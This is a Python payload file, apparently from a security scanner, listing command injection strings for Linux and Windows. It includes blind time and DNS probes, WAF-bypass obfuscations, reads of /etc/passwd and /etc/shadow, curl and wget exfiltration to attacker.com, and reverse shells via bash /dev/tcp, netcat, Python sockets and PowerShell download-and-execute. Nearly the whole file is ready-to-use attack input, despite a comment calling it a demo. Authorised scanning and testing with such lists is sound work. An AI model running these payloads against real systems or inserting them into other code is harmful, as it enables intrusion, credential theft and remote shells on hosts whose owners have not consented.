# payloads/cmdi.py
"""
Advanced Command Injection Payloads
- Covers Linux, Windows
- Blind (time, DNS, file exfiltration)
- WAF bypass & obfuscation
- Encoded, polyglots, background execution
"""

cmdi_payloads = {
    "linux_basic": [
        "test; id",
        "test && whoami",
        "test || uname -a",
        "`id`",
        "$(whoami)",
        "test; echo CMDI",
    ],

    "windows_basic": [
        "test & whoami",
        "test | dir",
        "test && type C:\\windows\\win.ini",
        "test || hostname",
        "`whoami`",
        "test & echo CMDI",
    ],

    "blind_time": [
        "test; sleep 5",
        "test && ping -c 5 127.0.0.1",
        "test | timeout 5",   # Windows
        "test & powershell Start-Sleep 5",
        "test; perl -e 'sleep 5'",
        "test; python -c \"import time;time.sleep(5)\"",
    ],

    "blind_dns": [
        "test; nslookup attacker.com",
        "test; dig attacker.com",
        "test; curl http://attacker.com/`whoami`",
        "test; wget http://attacker.com/`id`",
        "test & powershell Invoke-WebRequest http://attacker.com/$(whoami)",
    ],

    "obfuscation": [
        "test; `wh``oami`",
        "test; $((id))",
        "test; {id,uname,-a}",
        "test; cat</etc/passwd",
        "test; who$()ami",
        "test; ev`echo al` id",
        "test&^whoami",   # Windows bypass
        "test%0Awhoami",  # Encoded line break
        "test%26whoami",  # Encoded '&'
        "test; IFS=, cat<<<id",
    ],

    "polyglot": [
        "test;id|whoami&uname -a",
        "test||id|whoami",
        "test;%0Aid%0Awhoami",
        "test & (id;pwd;uname -a)",
    ],

    "advanced_chaining": [
        "test; id; uname -a; pwd",
        "test && (id; hostname; uname -a)",
        "test & net user",   # Windows local users
        "test & ipconfig /all",
        "test & dir C:\\Users",
    ],

    "file_exfiltration": [
        "test; cat /etc/passwd",
        "test; cat /etc/shadow",
        "test & type C:\\boot.ini",
        "test & type C:\\Windows\\System32\\drivers\\etc\\hosts",
    ],

    "reverse_shells": [
        # Non-destructive demo — real scanners should simulate
        "test; bash -i >& /dev/tcp/attacker.com/4444 0>&1",
        "test; nc attacker.com 4444 -e /bin/sh",
        "test; python -c 'import socket,os,pty;s=socket.socket();s.connect((\"attacker.com\",4444));[os.dup2(s.fileno(),fd) for fd in (0,1,2)];pty.spawn(\"/bin/sh\")'",
        "test & powershell IEX(New-Object Net.WebClient).DownloadString('http://attacker.com/shell.ps1')",
    ],
}


def get_cmdi_payloads(category: str = None):
    """
    Retrieve command injection payloads by category.
    :param category: optional category ('linux_basic', 'windows_basic', 'blind_time', etc.)
    :return: list of payloads
    """
    if category and category in cmdi_payloads:
        return cmdi_payloads[category]
    return [p for cat in cmdi_payloads.values() for p in cat]
